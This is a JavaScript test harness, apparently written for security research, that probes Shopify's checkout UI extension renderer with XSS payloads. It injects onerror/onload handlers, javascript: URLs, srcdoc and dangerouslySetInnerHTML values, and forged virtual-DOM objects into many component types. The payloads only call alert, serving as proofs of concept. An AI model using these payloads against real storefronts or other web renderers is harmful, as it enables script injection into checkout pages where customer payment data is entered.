// Shopify checkout UI extension test, own stores only (intent 8257). ?p=FAMILY.NAME in the script address picks one component.
(function(){
 var st=''; try{ throw new Error('x'); }catch(e){ st=String(e.stack); }
 var m=/[?&]p=([on])\.([a-zA-Z0-9_-]+)/.exec(st), fam=m?m[1]:'n', c=m?m[2]:'none';
 var H='<img src=zq onerror=alert(document.domain)><svg onload=alert(document.domain)>', J='javascript:alert(document.domain)', X={__html:H};
 var names={inert:'#inert',hashtext:'#text',ctorname:'constructor',proto:'__proto__'};
 var objs={ohtml:X,ovnode:{type:'img',props:{src:'zq',onerror:'alert(1)'},key:null,ref:null},octor:{constructor:undefined,type:'div',props:{dangerouslySetInnerHTML:X},key:null,ref:null,__v:1,__b:1},oarr:[{constructor:undefined,type:'div',props:{dangerouslySetInnerHTML:X},key:null,ref:null}]};
 shopify.extend('purchase.checkout.block.render',function(a){
  if(fam==='o'){
   var kids=[{id:'1',kind:1,type:'Text',props:{},children:[{id:'2',kind:2,text:'zqone o.'+c}]}];
   var P={to:J,href:J,src:J,srcdoc:H,action:J,innerHTML:H,dangerouslySetInnerHTML:X,accessibilityLabel:'zq|o|'+c};
   if(objs[c]) kids.push({id:'3',kind:1,type:'Banner',props:{title:objs[c]},children:[]},{id:'4',kind:1,type:'Heading',props:{},children:[{id:'5',kind:2,text:objs[c]}]});
   else kids.push({id:'3',kind:1,type:names[c]||c,props:P,children:[{id:'4',kind:2,text:H}]});
   a.channel(0,kids); return;
  }
  var t=document.createElement('s-text'); t.appendChild(document.createTextNode('zqone n.'+c)); document.body.appendChild(t);
  try{ var e=document.createElement(/^raw-/.test(c)?c.slice(4):'s-'+c); var at={accessibilitylabel:'zq|n|'+c,href:J,src:J,srcdoc:H,action:J,label:H,heading:H,error:H,placeholder:H,value:H,name:'zq',datetime:H,policy:'sms-marketing',id:'zq-'+c}; for(var k in at) try{ e.setAttribute(k,at[k]); }catch(x){} if(!/field|area|chat/.test(c)) e.appendChild(document.createTextNode(H)); document.body.appendChild(e); }catch(x){ t.appendChild(document.createTextNode(' refused in the worker: '+x.message)); }
 });
})();
